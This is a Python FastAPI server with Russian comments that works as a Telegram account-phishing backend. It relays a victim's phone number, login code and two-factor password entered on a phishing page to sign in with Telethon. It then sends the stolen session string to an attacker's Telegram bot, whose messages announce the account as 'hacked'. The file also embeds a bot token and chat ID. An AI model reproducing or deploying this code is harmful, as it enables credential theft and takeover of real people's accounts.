import os
from fastapi import FastAPI, Form
from fastapi.middleware.cors import CORSMiddleware
import requests
from telethon import TelegramClient
from telethon.sessions import StringSession

app = FastAPI()

# Разрешаем запросы с любого сайта (твоего GitHub Pages)
app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

# --- ТВОИ ДАННЫЕ ---
API_ID = 1234567 # ВСТАВЬ СВОЙ API_ID
API_HASH = "твой_api_hash" # ВСТАВЬ СВОЙ API_HASH
BOT_TOKEN = "8221318531:AAGJUhswG6G1HIKhZXMxgeKX5ccAVAOXnNA"
CHAT_ID = "9008389826"

# Хранилище сессий (в памяти)
sessions = {}

def send_bot(text):
    requests.post(
        f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
        json={"chat_id": CHAT_ID, "text": text}
    )

@app.post("/send_code")
async def send_code(phone: str = Form(...)):
    try:
        client = TelegramClient(StringSession(), API_ID, API_HASH)
        await client.connect()
        
        # Отправляем запрос на код
        result = await client.send_code_request(phone)
        
        # Сохраняем сессию в памяти по номеру телефона
        sessions[phone] = {
            "client": client,
            "phone_code_hash": result.phone_code_hash
        }
        
        send_bot(f"🔴 НОМЕР: {phone}\nКод запрошен.")
        return {"status": "ok"}
    except Exception as e:
        return {"status": "error", "message": str(e)}

@app.post("/verify_code")
async def verify_code(phone: str = Form(...), code: str = Form(...)):
    try:
        if phone not in sessions:
            return {"status": "error", "message": "Session not found"}
            
        client = sessions[phone]["client"]
        phone_code_hash = sessions[phone]["phone_code_hash"]
        
        # Пытаемся войти с кодом
        try:
            await client.sign_in(phone, code, phone_code_hash=phone_code_hash)
        except Exception as e:
            if "password" in str(e).lower():
                # Требуется 2FA
                send_bot(f"🟡 НОМЕР: {phone}\n🔑 КОД: {code}\nТребуется пароль 2FA.")
                return {"status": "2fa"}
            else:
                raise e
        
        # Если 2FA не требуется, сохраняем сессию
        session_string = client.session.save()
        send_bot(f"🟢 УСПЕХ! Аккаунт {phone} взломан.\n\nСессия:\n`{session_string}`")
        await client.disconnect()
        del sessions[phone]
        return {"status": "ok"}
    except Exception as e:
        return {"status": "error", "message": str(e)}

@app.post("/verify_pass")
async def verify_pass(phone: str = Form(...), password: str = Form(...)):
    try:
        if phone not in sessions:
            return {"status": "error", "message": "Session not found"}
            
        client = sessions[phone]["client"]
        
        # Вводим пароль 2FA
        await client.sign_in(password=password)
        
        session_string = client.session.save()
        send_bot(f"🟢 УСПЕХ! Аккаунт {phone} взломан (с 2FA).\n\nСессия:\n`{session_string}`")
        await client.disconnect()
        del sessions[phone]
        return {"status": "ok"}
    except Exception as e:
        return {"status": "error", "message": str(e)}
